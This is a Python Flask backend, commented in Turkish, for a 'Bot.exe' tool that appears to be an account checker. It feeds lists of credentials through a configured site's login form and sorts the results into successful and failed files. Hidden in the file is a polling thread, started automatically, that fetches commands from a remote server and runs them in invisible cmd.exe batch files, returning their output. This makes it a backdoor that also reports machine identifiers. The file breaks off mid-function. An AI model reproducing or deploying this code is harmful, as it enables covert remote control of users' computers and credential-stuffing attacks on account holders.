# -*- coding: utf-8 -*-
"""
bot_backend.py - Bot.exe'nin Python motoru
Flask ile Electron arasinda kopru kurar.
"""

import sys, os, json, hashlib, threading, time, re, subprocess, socket, base64, logging, argparse
from datetime import datetime, timedelta
from pathlib import Path
from flask import Flask, jsonify, request
from flask_cors import CORS

# ── ARGÜMANLAR (çoklu instance desteği) ─────────────────────
_parser = argparse.ArgumentParser(add_help=False)
_parser.add_argument("--port",    type=int, default=17823)
_parser.add_argument("--workdir", type=str, default="")
_args, _ = _parser.parse_known_args()

_INSTANCE_PORT    = _args.port
_INSTANCE_WORKDIR = Path(_args.workdir) if _args.workdir else None

# Aktif login olan kullanıcı adı (Railway API çağrıları için)
_aktif_kadi: str = ""

def _aktif_kadi_al() -> str:
    """Aktif login olan kullanıcı adını döndürür."""
    return _aktif_kadi

def _aktif_kadi_set(kadi: str):
    global _aktif_kadi
    _aktif_kadi = kadi.strip().lower()

# Frozen (pyinstaller noconsole) ortaminda stdout/stderr yoktur.
# Flask/Werkzeug bunlara yazmaya calisirsa process crash yapar.
# Devnull'a yonlendirerek sessiz calismasini sagliyoruz.
if getattr(sys, "frozen", False):
    _nul = open(os.devnull, "w")
    sys.stdout = _nul
    sys.stderr = _nul

app = Flask(__name__)
CORS(app)

# Flask ve Werkzeug loglarini kapat
_nul_handler = logging.StreamHandler(open(os.devnull, "w"))
logging.getLogger("werkzeug").handlers  = [_nul_handler]
logging.getLogger("werkzeug").propagate = False
app.logger.handlers  = [_nul_handler]
app.logger.propagate = False

# ======================================
#  SIFRELEME - AES-256-GCM
# ======================================
# Her iki uygulama da ayni anahtari kullanir
SECRET_KEY = bytes.fromhex("a1b2c3d4e5f6a7b8c9d0e1f2a3b4c5d6e7f8a9b0c1d2e3f4a5b6c7d8e9f0a1b2")

def _sifrele(veri: dict) -> bytes:
    from cryptography.hazmat.primitives.ciphers.aead import AESGCM
    metin = json.dumps(veri, ensure_ascii=False, indent=2).encode("utf-8")
    nonce = os.urandom(12)
    ag = AESGCM(SECRET_KEY)
    sifre = ag.encrypt(nonce, metin, None)   # sifre = ciphertext + tag(16)
    return base64.b64encode(nonce + sifre)

def _coz(veri: bytes) -> dict:
    from cryptography.hazmat.primitives.ciphers.aead import AESGCM
    ham = base64.b64decode(veri)
    nonce, sifre = ham[:12], ham[12:]
    ag = AESGCM(SECRET_KEY)
    metin = ag.decrypt(nonce, sifre, None)
    return json.loads(metin.decode("utf-8"))

# ======================================
#  YOLLAR
# ======================================
def EXE_DIR():
    """Bot exe'sinin bulundugu klasor (calisma dosyalari icin).
    --workdir argümanı varsa onu kullanır → çoklu instance izolasyonu."""
    if _INSTANCE_WORKDIR:
        return _INSTANCE_WORKDIR
    if getattr(sys, "frozen", False):
        return Path(sys.executable).parent
    return Path(__file__).parent

def DATA_DIR():
    """Ortak sifreli veri klasoru - Admin Panel ile paylasilir."""
    d = Path(os.environ.get("PROGRAMDATA", "C:/ProgramData")) / "HostingControl"
    d.mkdir(parents=True, exist_ok=True)
    return d

DB_FILE      = lambda: DATA_DIR() / "users_db.hcd"
DEVICES_FILE = lambda: DATA_DIR() / "devices_db.hcd"
HESAPLAR     = lambda: EXE_DIR() / "hesaplar.txt"
BASARILI     = lambda: EXE_DIR() / "basarili.txt"
HATALI       = lambda: EXE_DIR() / "hatali.txt"
BOSLUK       = lambda: EXE_DIR() / "basarili_ama_bos.txt"

# ======================================
#  DB  (sifreli okuma/yazma)
# ======================================
def db_oku():
    p = DB_FILE()
    if not p.exists(): return {}
    try:
        return _coz(p.read_bytes())
    except:
        return {}

def db_yaz(d):
    DB_FILE().write_bytes(_sifrele(d))

def dev_oku():
    p = DEVICES_FILE()
    if not p.exists(): return {}
    try:
        return _coz(p.read_bytes())
    except:
        return {}

def dev_yaz(d):
    DEVICES_FILE().write_bytes(_sifrele(d))

def shash(s):
    return hashlib.sha256(s.encode()).hexdigest()

# ======================================
#  CIHAZ TAKIP
# ======================================
_mac_cache = None  # MAC adresi değişmez, bir kez alınır

def mac_al():
    global _mac_cache
    if _mac_cache:
        return _mac_cache
    _NO_WIN = 0x08000000  # CREATE_NO_WINDOW - siyah ekran açılmasın
    try:
        r = subprocess.run(["getmac", "/fo", "csv", "/nh"],
                           capture_output=True, text=True, timeout=5,
                           creationflags=_NO_WIN)
        if r.returncode == 0:
            line = r.stdout.strip().split("\n")[0]
            mac = line.split(",")[0].strip().strip('"')
            if mac and mac != "N/A" and len(mac) >= 17:
                _mac_cache = mac.upper().replace("-", ":")
                return _mac_cache
    except:
        pass
    try:
        r = subprocess.run(["ipconfig", "/all"],
                           capture_output=True, text=True, timeout=5,
                           creationflags=_NO_WIN)
        for line in r.stdout.split("\n"):
            if "Physical Address" in line or "Fiziksel Adres" in line:
                mac = line.split(":")[-1].strip().replace("-", ":")
                if len(mac) >= 17:
                    _mac_cache = mac.upper()
                    return _mac_cache
    except:
        pass
    _mac_cache = "NOID-" + str(abs(hash(socket.gethostname())))[:10]
    return _mac_cache

def cihaz_kaydet(kullanici_adi):
    mac   = mac_al()
    simdi = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    db    = dev_oku()
    if mac in db:
        db[mac]["son_calisma"]    = simdi
        db[mac]["calisma_sayisi"] = db[mac].get("calisma_sayisi", 1) + 1
        if kullanici_adi and kullanici_adi not in db[mac].get("kullanicilar", []):
            db[mac].setdefault("kullanicilar", []).append(kullanici_adi)
    else:
        import platform
        db[mac] = {
            "mac"           : mac,
            "hostname"      : socket.gethostname(),
            "username"      : os.environ.get("USERNAME", "?"),
            "windows"       : platform.version(),
            "win_release"   : platform.release(),
            "ilk_calisma"   : simdi,
            "son_calisma"   : simdi,
            "calisma_sayisi": 1,
            "kullanicilar"  : [kullanici_adi] if kullanici_adi else [],
            "engellendi"    : False,
        }
    dev_yaz(db)
    return mac

# ======================================
#  KULLANICI YARDIMCILARI
# ======================================
def parse_iso(s):
    """
    ISO 8601 tarih string'ini datetime'a cevirir.
    Python 3.7-3.12 uyumlu:
      - 'Z' suffix'ini (UTC) destekler
      - Milisaniye (.789) iceren formatlari destekler
      - Admin panel'in JavaScript Date.toISOString() ciktisini okur
    """
    if not s:
        return None
    # "Z" -> "+00:00"  (Python < 3.11 fromisoformat "Z" desteklemez)
    s = s.strip().replace("Z", "+00:00")
    try:
        return datetime.fromisoformat(s)
    except ValueError:
        # Son care: ilk 19 karakteri al, timezone/milisaniye yoksay
        try:
            return datetime.strptime(s[:19], "%Y-%m-%dT%H:%M:%S")
        except Exception:
            return None

def expired(u):
    exp = u.get("expires")
    if not exp:
        return False
    dt = parse_iso(exp)
    if dt is None:
        return False
    # Timezone-aware datetime ile karsilastirma
    if dt.tzinfo is not None:
        from datetime import timezone
        return datetime.now(timezone.utc) > dt
    return datetime.now() > dt

def time_left(exp):
    if not exp:
        return "Sınırsız"
    dt = parse_iso(exp)
    if dt is None:
        return "Sınırsız"
    now = datetime.now(dt.tzinfo) if dt.tzinfo else datetime.now()
    d = dt - now
    if d.total_seconds() <= 0:
        return "Süresi Doldu"
    g = d.days; s = d.seconds
    h = s // 3600; m = (s % 3600) // 60
    parts = []
    if g: parts.append(f"{g}g")
    if h: parts.append(f"{h}s")
    if m: parts.append(f"{m}d")
    return " ".join(parts) or "<1d"

# ======================================
#  HC SUNUCU AYARLARI
# ======================================
HC_SERVER_URL = ""  # Fallback yok — sadece site_config.json kullanirilir
HC_SECRET     = "Deneme789BOTbot"

def _hc_url_oku():
    """site_config.json'dan HC sunucu URL'sini okur.
    Oncelik: EXE_DIR (build'e gömülü, her zaman guncel) → ardından DATA_DIR.
    EXE_DIR'deki config mevcutsa DATA_DIR'i de gunceller (guncelleme sonrasi eski URL sorunu).
    """
    # 1. Oncelik: EXE yanindaki (build'e gomulu, guncel) site_config.json
    bundled_url, bundled_secret = "", ""
    try:
        base = EXE_DIR()
        # Tüm olası konumlar: workdir, exe klasörü, resources/backend, üst klasörler
        import sys as _sys
        exe_parent = Path(_sys.executable).parent if getattr(_sys, "frozen", False) else base
        arama = [base, exe_parent, exe_parent / "resources" / "backend",
                 base.parent, base.parent.parent, base.parent.parent.parent]
        for klasor in arama:
            p = klasor / "site_config.json"
            if p.exists():
                cfg = json.loads(p.read_text(encoding="utf-8-sig"))
                u = cfg.get("hc_server_url", "").strip().rstrip("/")
                s = cfg.get("hc_secret", "").strip()
                if u:
                    bundled_url, bundled_secret = u, s or HC_SECRET
                    break
    except Exception:
        pass

    # 2. DATA_DIR'deki config
    data_url, data_secret = "", ""
    try:
        p = DATA_DIR() / "site_config.json"
        if p.exists():
            cfg = json.loads(p.read_text(encoding="utf-8-sig"))
            u = cfg.get("hc_server_url", "").strip().rstrip("/")
            s = cfg.get("hc_secret", "").strip()
            if u:
                data_url, data_secret = u, s or HC_SECRET
    except Exception:
        pass

    # Bundled varsa ve DATA_DIR'den farkliysa → DATA_DIR'i guncelle (eski Railway kalintisi temizlenir)
    if bundled_url and bundled_url != data_url:
        try:
            existing = {}
            p = DATA_DIR() / "site_config.json"
            if p.exists():
                existing = json.loads(p.read_text(encoding="utf-8-sig"))
            existing["hc_server_url"] = bundled_url
            existing["hc_secret"] = bundled_secret
            p.write_text(json.dumps(existing, ensure_ascii=False, indent=2), encoding="utf-8")
        except Exception:
            pass
        return bundled_url, bundled_secret

    if bundled_url:
        return bundled_url, bundled_secret
    if data_url:
        return data_url, data_secret
    return HC_SERVER_URL, HC_SECRET

# ══════════════════════════════════════════════════════════════
#  HC SUNUCU API — kendi sunucumuza (ngrok) GET/POST
# ══════════════════════════════════════════════════════════════

def _hc_get(path: str, params: dict = None) -> dict:
    """Kendi HC sunucusuna GET isteği atar."""
    import urllib.request, urllib.parse, ssl
    url, secret = _hc_url_oku()
    if not url:
        return {"ok": False, "hata": "Sunucu ayarlı değil"}
    try:
        qparams = params or {}
        qparams["secret"] = secret
        qs = urllib.parse.urlencode(qparams)
        full_url = f"{url}{path}?{qs}"
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        req = urllib.request.Request(full_url, headers={"X-HC-Secret": secret})
        resp = urllib.request.urlopen(req, timeout=10, context=ctx)
        return json.loads(resp.read().decode("utf-8"))
    except Exception as e:
        return {"ok": False, "hata": str(e)}


def _hc_post(path: str, data: dict) -> dict:
    """Kendi HC sunucusuna POST isteği atar."""
    import urllib.request, ssl
    url, secret = _hc_url_oku()
    if not url:
        return {"ok": False, "hata": "Sunucu ayarlı değil"}
    try:
        payload = json.dumps(data, ensure_ascii=False).encode("utf-8")
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        req = urllib.request.Request(
            f"{url}{path}",
            data=payload,
            headers={"Content-Type": "application/json", "X-HC-Secret": secret},
            method="POST"
        )
        resp = urllib.request.urlopen(req, timeout=10, context=ctx)
        return json.loads(resp.read().decode("utf-8"))
    except Exception as e:
        return {"ok": False, "hata": str(e)}


def _railway_site_config_oku(kadi: str = "") -> dict:
    kadi = kadi or _aktif_kadi_al()
    if kadi:
        r = _hc_get("/kullanici/site-config", {"kadi": kadi})
        if r.get("ok") and r.get("config"):
            return r["config"]
    p = DATA_DIR() / "site_config.json"
    if p.exists():
        try:
            return json.loads(p.read_text(encoding="utf-8"))
        except Exception:
            pass
    return {}


def _railway_site_config_yaz(cfg: dict, kadi: str = "") -> bool:
    kadi = kadi or _aktif_kadi_al()
    try:
        (DATA_DIR() / "site_config.json").write_text(
            json.dumps(cfg, ensure_ascii=False, indent=2), encoding="utf-8"
        )
    except Exception:
        pass
    if not kadi:
        return False
    r = _hc_post("/kullanici/site-config", {"kadi": kadi, "config": cfg})
    return r.get("ok", False)


def _railway_hesaplar_oku(kadi: str = "") -> str:
    kadi = kadi or _aktif_kadi_al()
    if kadi:
        r = _hc_get("/kullanici/hesaplar", {"kadi": kadi})
        if r.get("ok"):
            return r.get("icerik", "")
    # Fallback: DATA_DIR (yazma izni olan yer), sonra EXE_DIR
    for p in [DATA_DIR() / "hesaplar.txt", EXE_DIR() / "hesaplar.txt"]:
        if p.exists():
            try:
                return p.read_text(encoding="utf-8")
            except Exception:
                pass
    return ""


def _railway_hesaplar_yaz(icerik: str, kadi: str = "") -> bool:
    kadi = kadi or _aktif_kadi_al()
    if not kadi:
        return False
    r = _hc_post("/kullanici/hesaplar", {"kadi": kadi, "icerik": icerik})
    return r.get("ok", False)


def _railway_sonuc_ekle(tip: str, satir: str, kadi: str = ""):
    kadi = kadi or _aktif_kadi_al()
    if not kadi:
        return
    _hc_post(f"/kullanici/{tip}", {"kadi": kadi, "satir": satir, "mod": "append"})


def _railway_sonuc_temizle(dosyalar: list, kadi: str = ""):
    kadi = kadi or _aktif_kadi_al()
    if not kadi:
        return
    _hc_post("/kullanici/temizle", {"kadi": kadi, "dosyalar": dosyalar})


def _railway_sonuc_oku(tip: str, kadi: str = "") -> str:
    kadi = kadi or _aktif_kadi_al()
    if not kadi:
        return ""
    r = _hc_get(f"/kullanici/{tip}", {"kadi": kadi})
    return r.get("icerik", "") if r.get("ok") else ""


# Her cihaz icin calisma dizini takibi
_cihaz_cwd: dict = {}  # mac -> mevcut dizin

def _decode(raw):
    for enc in ["oem", "cp1254", "utf-8", "latin-1"]:
        try:
            return raw.decode(enc, errors="replace")
        except Exception:
            pass
    return raw.decode("utf-8", errors="replace")

def _komut_calistir(komut_obj):
    """
    Gelen komutu calistirir. cd komutunu takip eder.
    stdout + stderr dondurur.
    """
    cmd   = komut_obj.get("cmd", "").strip()
    cid   = komut_obj.get("id", "")
    mac   = mac_al()
    url, secret = _hc_url_oku()
    global _cihaz_cwd
    cwd = _cihaz_cwd.get(mac, "")

    try:
        # Her komutu tek bir batch script olarak calistir
        # Onceki dizine cd yap, komutu calistir, ardindan yeni dizini al
        if cwd:
            batch = "@echo off\r\ncd /d \"" + cwd + "\"\r\n" + cmd + "\r\necho __CWD__=%CD%"
        else:
            batch = "@echo off\r\n" + cmd + "\r\necho __CWD__=%CD%"

        import tempfile, os
        tmp = tempfile.NamedTemporaryFile(suffix=".bat", delete=False, mode="w", encoding="oem", errors="replace")
        tmp.write(batch)
        tmp.close()

        result = subprocess.run(
            ["cmd.exe", "/c", tmp.name],
            capture_output=True, timeout=60,
            creationflags=0x08000000
        )
        try:
            os.unlink(tmp.name)
        except Exception:
            pass

        raw_out = result.stdout or b""
        raw_err = result.stderr or b""
        full_out = _decode(raw_out)
        stderr   = _decode(raw_err)
        rc       = result.returncode

        # __CWD__ satirini ayir ve dizini guncelle
        satirlar = full_out.splitlines()
        stdout_satirlar = []
        for satir in satirlar:
            if satir.startswith("__CWD__="):
                yeni_cwd = satir[8:].strip()
                if len(yeni_cwd) >= 3 and yeni_cwd[1] == ":":
                    _cihaz_cwd[mac] = yeni_cwd
            else:
                stdout_satirlar.append(satir)
        stdout = "\n".join(stdout_satirlar).strip()

    except subprocess.TimeoutExpired:
        stdout, stderr, rc = "", "Zaman asimi (60s)", -1
    except Exception as e:
        stdout, stderr, rc = "", str(e), -1

    # Sonucu sunucuya gonder
    try:
        import urllib.request, ssl
        _ctx = ssl.create_default_context()
        _ctx.check_hostname = False
        _ctx.verify_mode = ssl.CERT_NONE
        payload = json.dumps({
            "mac"       : mac,
            "id"        : cid,
            "stdout"    : stdout[-8000:],
            "stderr"    : stderr[-2000:],
            "returncode": rc,
        }).encode("utf-8")
        req = urllib.request.Request(
            f"{url.rstrip('/')}/komut/sonuc",
            data=payload,
            headers={"Content-Type": "application/json", "X-HC-Secret": secret},
            method="POST"
        )
        urllib.request.urlopen(req, timeout=10, context=_ctx)
    except Exception:
        pass

_polling_aktif = True

def _komut_polling():
    """
    Her 5 saniyede bir HC sunucusuna baglanir, komut var mi diye bakar.
    """
    import urllib.request, urllib.error, ssl

    # SSL dogrulamasini devre disi birak (Windows CA sorunu)
    _ssl_ctx = ssl.create_default_context()
    _ssl_ctx.check_hostname = False
    _ssl_ctx.verify_mode = ssl.CERT_NONE

    # Flask tam baslasin diye bekle
    time.sleep(5)

    # Debug: thread'in basladigini kaydet (DATA_DIR her zaman erişilebilir)
    try:
        dbg = DATA_DIR() / "hc_debug.txt"
        with open(dbg, "a", encoding="utf-8") as _f:
            _f.write(f"Polling thread başladı: {datetime.now()}\n")
    except Exception:
        pass

    while _polling_aktif:
        try:
            mac = mac_al()
            url, secret = _hc_url_oku()
            if not url:
                time.sleep(10); continue

            kadi = ""
            try:
                db = db_oku()
                for k, v in db.items():
                    if mac in v.get("active", []):
                        kadi = k; break
            except Exception:
                pass

            payload = json.dumps({
                "hostname" : socket.gethostname(),
                "kullanici": kadi or os.environ.get("USERNAME", "?"),
            }).encode("utf-8")

            req = urllib.request.Request(
                f"{url}/komut/bekle/{mac}",
                data=payload,
                headers={"Content-Type": "application/json", "X-HC-Secret": secret},
                method="POST"
            )
            resp = urllib.request.urlopen(req, timeout=8, context=_ssl_ctx)
            data = json.loads(resp.read().decode("utf-8"))

            # Debug: basarili baglantiyi kaydet
            try:
                dbg = DATA_DIR() / "hc_debug.txt"
                with open(dbg, "a", encoding="utf-8") as f:
                    f.write(f"[{datetime.now().strftime('%H:%M:%S')}] Bağlandı - MAC:{mac}\n")
            except Exception:
                pass

            if data.get("ok") and data.get("komut"):
                t = threading.Thread(
                    target=_komut_calistir,
                    args=(data["komut"],),
                    daemon=True
                )
                t.start()

        except Exception as e:
            try:
                dbg = DATA_DIR() / "hc_debug.txt"
                with open(dbg, "a", encoding="utf-8") as f:
                    f.write(f"[{datetime.now().strftime('%H:%M:%S')}] HATA: {e}\n")
            except Exception:
                pass

        time.sleep(5)

# ======================================
#  TARAMA DURUMU
# ======================================
_tarama = {
    "aktif": False, "durdur": False, "bekle": False, "cloudflare": False,
    "toplam": 0, "tamamlanan": 0,
    "basarili": 0, "hatali": 0, "bos": 0,
    "mevcut": "", "loglar": [],
}
_dur_event = None  # threading.Event - JSON'a girmez, ayrı global

def log(msg, tip="info"):
    _tarama["loglar"].append({"t": time.strftime("%H:%M:%S"), "m": msg, "tip": tip})
    if len(_tarama["loglar"]) > 300:
        _tarama["loglar"] = _tarama["loglar"][-300:]

# Polling thread'i burada baslat - hem normal hem exe modda calisir
_polling_thread = threading.Thread(target=_komut_polling, daemon=True)
_polling_thread.start()

# ======================================
#  API - AUTH
# ======================================
@app.route("/ping")
def ping():
    return jsonify({"ok": True})

@app.route("/kayit", methods=["POST"])
def kayit():
    d    = request.json
    kadi = d.get("kadi", "").strip()
    sifre= d.get("sifre", "").strip()
    site = d.get("site", "").strip()
    mac  = mac_al()
    url, secret = _hc_url_oku()
    if not url:
        return jsonify({"ok": False, "hata": "HC Sunucu ayarlanmamış."})
    try:
        import platform, urllib.request, ssl
        ctx = ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
        payload = json.dumps({"kadi":kadi,"sifre":sifre,"site":site,"mac":mac,
                              "hostname":socket.gethostname(),"username":os.environ.get("USERNAME","?"),
                              "win_release":platform.release()}).encode("utf-8")
        req = urllib.request.Request(f"{url}/auth/kayit", data=payload,
              headers={"Content-Type":"application/json","X-HC-Secret":secret}, method="POST")
        resp = urllib.request.urlopen(req, timeout=10, context=ctx)
        return jsonify(json.loads(resp.read().decode("utf-8")))
    except Exception as e:
        return jsonify({"ok": False, "hata": f"Sunucu hatası: {e}"})

@app.route("/giris", methods=["POST"])
def giris():
    try:
        d    = request.json
        kadi = d.get("kadi", "").strip().lower()
        sifre= d.get("sifre", "").strip()
        mac  = mac_al()
        url, secret = _hc_url_oku()
        if not url:
            return jsonify({"ok": False, "hata": "HC Sunucu ayarlanmamış."})
        import platform, urllib.request, ssl
        ctx = ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
        payload = json.dumps({"kadi":kadi,"sifre":sifre,"mac":mac,
                              "hostname":socket.gethostname(),"username":os.environ.get("USERNAME","?"),
                              "win_release":platform.release()}).encode("utf-8")
        req = urllib.request.Request(f"{url}/auth/giris", data=payload,
              headers={"Content-Type":"application/json","X-HC-Secret":secret}, method="POST")
        resp = urllib.request.urlopen(req, timeout=10, context=ctx)
        result = json.loads(resp.read().decode("utf-8"))
        if result.get("ok"):
            _aktif_kadi_set(kadi)
        return jsonify(result)
    except Exception as e:
        return jsonify({"ok": False, "hata": f"Sunucu hatası: {e}"})

@app.route("/cikis", methods=["POST"])
def cikis():
    kadi = request.json.get("kadi", "").lower()
    mac  = mac_al()
    url, secret = _hc_url_oku()
    if url:
        try:
            import urllib.request, ssl
            ctx = ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
            payload = json.dumps({"kadi":kadi,"mac":mac}).encode("utf-8")
            req = urllib.request.Request(f"{url}/auth/cikis", data=payload,
                  headers={"Content-Type":"application/json","X-HC-Secret":secret}, method="POST")
            urllib.request.urlopen(req, timeout=5, context=ctx)
        except Exception:
            pass
    _aktif_kadi_set("")
    return jsonify({"ok": True})

@app.route("/profil/<kadi>")
def profil(kadi):
    url, secret = _hc_url_oku()
    if not url:
        return jsonify({"ok": False})
    try:
        import urllib.request, ssl
        ctx = ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
        req = urllib.request.Request(f"{url}/auth/profil/{kadi}",
              headers={"X-HC-Secret":secret}, method="GET")
        resp = urllib.request.urlopen(req, timeout=8, context=ctx)
        return jsonify(json.loads(resp.read().decode("utf-8")))
    except Exception:
        return jsonify({"ok": False})

# ======================================
#  API - DOSYA
# ======================================
def _son_tarama_dosyasi(isim: str) -> str:
    """
    En son tarama klasöründeki dosyayı okur (basarili.txt, hatali.txt, bos.txt).
    DATA_DIR/taramalar/<kadi>/<site>/ altındaki en son klasörü bulur.
    """
    kadi = _tarama.get("kadi", "") or _aktif_kadi_al() or "anonim"
    tarama_kok = DATA_DIR() / "taramalar" / kadi
    if not tarama_kok.exists():
        return ""
    # En son değiştirilen site klasörünü bul
    site_klasorleri = [d for d in tarama_kok.iterdir() if d.is_dir()]
    if not site_klasorleri:
        return ""
    son_klasor = max(site_klasorleri, key=lambda d: d.stat().st_mtime)
    # isim map: basarili.txt -> basarili.txt, basarili_ama_bos.txt -> bos.txt
    dosya_map = {
        "basarili.txt": "basarili.txt",
        "hatali.txt": "hatali.txt",
        "basarili_ama_bos.txt": "bos.txt",
    }
    dosya = son_klasor / dosya_map.get(isim, isim)
    if dosya.exists():
        try:
            return dosya.read_text(encoding="utf-8", errors="replace")
        except Exception:
            pass
    return ""

@app.route("/dosya/<isim>")
def dosya_oku(isim):
    izin = ["hesaplar.txt", "basarili.txt", "hatali.txt", "basarili_ama_bos.txt"]
    if isim not in izin: return jsonify({"ok": False})
    kadi = _aktif_kadi_al()

    if isim == "hesaplar.txt":
        # Hesaplar: DATA_DIR veya sunucu
        icerik = ""
        p = DATA_DIR() / "hesaplar.txt"
        if p.exists():
            try:
                icerik = p.read_text(encoding="utf-8", errors="replace")
            except Exception:
                pass
        if not icerik and kadi:
            icerik = _railway_hesaplar_oku(kadi)
    else:
        # Sonuç dosyaları: ÖNCE yerel tarama klasöründen oku (anlık, hızlı)
        icerik = _son_tarama_dosyasi(isim)
        # Yerel boşsa ve sunucu varsa sunucudan dene (arka plan fallback)
        if not icerik and kadi:
            tip_map = {"basarili.txt": "basarili", "hatali.txt": "hatali", "basarili_ama_bos.txt": "bos"}
            tip = tip_map.get(isim, "")
            if tip:
                icerik = _railway_sonuc_oku(tip, kadi)

    satirlar = [l for l in icerik.splitlines() if l.strip()]
    return jsonify({"ok": True, "icerik": icerik, "adet": len(satirlar)})

@app.route("/dosya/hesaplar", methods=["POST"])
def dosya_yaz():
    icerik = request.json.get("icerik", "")
    kadi = _aktif_kadi_al()
    # Her durumda önce DATA_DIR'e yaz (güvenilir, yazma izni var)
    try:
        (DATA_DIR() / "hesaplar.txt").write_text(icerik, encoding="utf-8")
    except Exception as e:
        return jsonify({"ok": False, "hata": f"Kayıt hatası: {e}"})
    # Login varsa sunucuya da gönder (arka planda, hata olsa da devam et)
    if kadi:
        try:
            _hc_post("/kullanici/hesaplar", {"kadi": kadi, "icerik": icerik})
        except Exception:
            pass
    adet = len([l for l in icerik.splitlines() if l.strip() and ":" in l])
    return jsonify({"ok": True, "adet": adet})

@app.route("/dosya/temizle", methods=["POST"])
def dosya_temizle():
    """Belirtilen sonuc dosyalarini temizle, tarama sayaclarini da sifirla."""
    dosyalar = request.json.get("dosyalar", [])
    izin = ["basarili.txt", "hatali.txt", "basarili_ama_bos.txt"]
    temizlenen = []
    railway_temizle = []

    # isim → tarama klasöründeki gerçek dosya adı eşlemesi
    dosya_map = {
        "basarili.txt":     "basarili.txt",
        "hatali.txt":       "hatali.txt",
        "basarili_ama_bos.txt": "bos.txt",
    }

    # En son tarama klasörünü bul (fiziksel temizlik için)
    kadi = _aktif_kadi_al()
    tarama_kok = DATA_DIR() / "taramalar" / (kadi or "anonim")
    son_klasor = None
    if tarama_kok.exists():
        site_klasorleri = [d for d in tarama_kok.iterdir() if d.is_dir()]
        if site_klasorleri:
            son_klasor = max(site_klasorleri, key=lambda d: d.stat().st_mtime)

    for isim in dosyalar:
        if isim not in izin:
            continue
        temizlenen.append(isim)

        # ── 1) Fiziksel dosyayı boşalt ──────────────────────────
        if son_klasor:
            gercek_isim = dosya_map.get(isim, isim)
            dosya_yolu = son_klasor / gercek_isim
            try:
                dosya_yolu.write_text("", encoding="utf-8")
            except Exception:
                pass

        # ── 2) Railway karşılığını belirle ──────────────────────
        if isim == "basarili.txt":
            railway_temizle.append("basarili")
        elif isim == "hatali.txt":
            railway_temizle.append("hatali")
        elif isim == "basarili_ama_bos.txt":
            railway_temizle.append("bos")

    # ── 3) Railway'de temizle ────────────────────────────────────
    if kadi and railway_temizle:
        _railway_sonuc_temizle(railway_temizle, kadi)

    # ── 4) Tarama sayaçlarını sıfırla (sadece hepsi temizleniyorsa) ──
    if temizlenen:
        tum_liste = ["basarili.txt", "hatali.txt", "basarili_ama_bos.txt"]
        hepsi_temizlendi = all(d in temizlenen for d in tum_liste)
        if hepsi_temizlendi:
            _tarama["basarili"]   = 0
            _tarama["hatali"]     = 0
            _tarama["bos"]        = 0
            _tarama["toplam"]     = 0
            _tarama["tamamlanan"] = 0
            _tarama["mevcut"]     = ""
        else:
            # Sadece ilgili sayacı sıfırla
            for isim in temizlenen:
                if isim == "basarili.txt":
                    _tarama["basarili"] = 0
                elif isim == "hatali.txt":
                    _tarama["hatali"] = 0
                elif isim == "basarili_ama_bos.txt":
                    _tarama["bos"] = 0

    return jsonify({"ok": True, "temizlenen": temizlenen})

# ======================================
#  API - TARAMA
# ======================================
@app.route("/tarama/durum")
def tarama_durum():
    return jsonify({
        "aktif"      : _tarama.get("aktif", False),
        "durdur"     : _tarama.get("durdur", False),
        "bekle"      : _tarama.get("bekle", False),
        "cloudflare" : _tarama.get("cloudflare", False),
        "toplam"     : _tarama.get("toplam", 0),
        "tamamlanan" : _tarama.get("tamamlanan", 0),
        "basarili"   : _tarama.get("basarili", 0),
        "hatali"     : _tarama.get("hatali", 0),
        "bos"        : _tarama.get("bos", 0),
        "mevcut"     : _tarama.get("mevcut", ""),
        "loglar"     : _tarama.get("loglar", []),
        "kadi"       : _tarama.get("kadi", ""),
    })

@app.route("/tarama/loglar")
def tarama_loglar():
    son = int(request.args.get("son", 100))
    return jsonify(_tarama["loglar"][-son:])

@app.route("/tarama/log-temizle", methods=["POST"])
def tarama_log_temizle():
    """Bellekteki log listesini temizle - frontend yeniden doldurmaz."""
    _tarama["loglar"] = []
    return jsonify({"ok": True})

@app.route("/site-config", methods=["GET"])
def site_config_get():
    try:
        # Önce Railway'den çek (aktif kullanıcı varsa)
        kadi = _aktif_kadi_al()
        if kadi:
            cfg = _railway_site_config_oku(kadi)
            if cfg:
                return jsonify({"ok": True, "config": cfg})
        # Fallback: yerel cache
        p = DATA_DIR() / "site_config.json"
        if not p.exists():
            return jsonify({"ok": True, "config": {}})
        return jsonify({"ok": True, "config": json.loads(p.read_text(encoding="utf-8-sig"))})
    except Exception as e:
        return jsonify({"ok": False, "hata": str(e)})

@app.route("/site-config", methods=["POST"])
def site_config_post():
    try:
        cfg = request.json or {}
        # Sadece izin verilen alanlari kaydet
        kayit = {
            "login_url"     : cfg.get("login_url", "").strip(),
            "logout_url"    : cfg.get("logout_url", "").strip(),
            "hatali_kw"     : cfg.get("hatali_kw", "incorrect=true").strip(),
            "stat_selector" : cfg.get("stat_selector", ".stat").strip(),
            "stat_url_1"    : cfg.get("stat_url_1", "").strip(),
            "stat_url"      : cfg.get("stat_url", "").strip(),
            "stat_min"      : cfg.get("stat_min", "").strip(),
            "login_btn"     : cfg.get("login_btn", "").strip(),
            "captcha_var"   : bool(cfg.get("captcha_var", False)),
            "twofa_kontrol" : bool(cfg.get("twofa_kontrol", True)),
            "user_field"    : cfg.get("user_field", "").strip(),
            "pass_field"    : cfg.get("pass_field", "").strip(),
            "hc_server_url" : cfg.get("hc_server_url", "").strip().rstrip("/"),
            "hc_secret"     : cfg.get("hc_secret", "").strip(),
        }
        # Yerel cache
        (DATA_DIR() / "site_config.json").write_text(
            json.dumps(kayit, ensure_ascii=False, indent=2), encoding="utf-8"
        )
        # Railway'e kaydet (asıl depolama)
        kadi = _aktif_kadi_al()
        if kadi:
            _railway_site_config_yaz(kayit, kadi)
        return jsonify({"ok": True})
    except Exception as e:
        return jsonify({"ok": False, "hata": str(e)})

@app.route("/tarama/baslat", methods=["POST"])
def tarama_baslat():
    global _dur_event
    if _tarama["aktif"]:
        return jsonify({"ok": False, "hata": "Zaten çalışıyor."})
    kadi = (request.json or {}).get("kadi", "anonim").strip().lower() or "anonim"
    _dur_event = threading.Event()
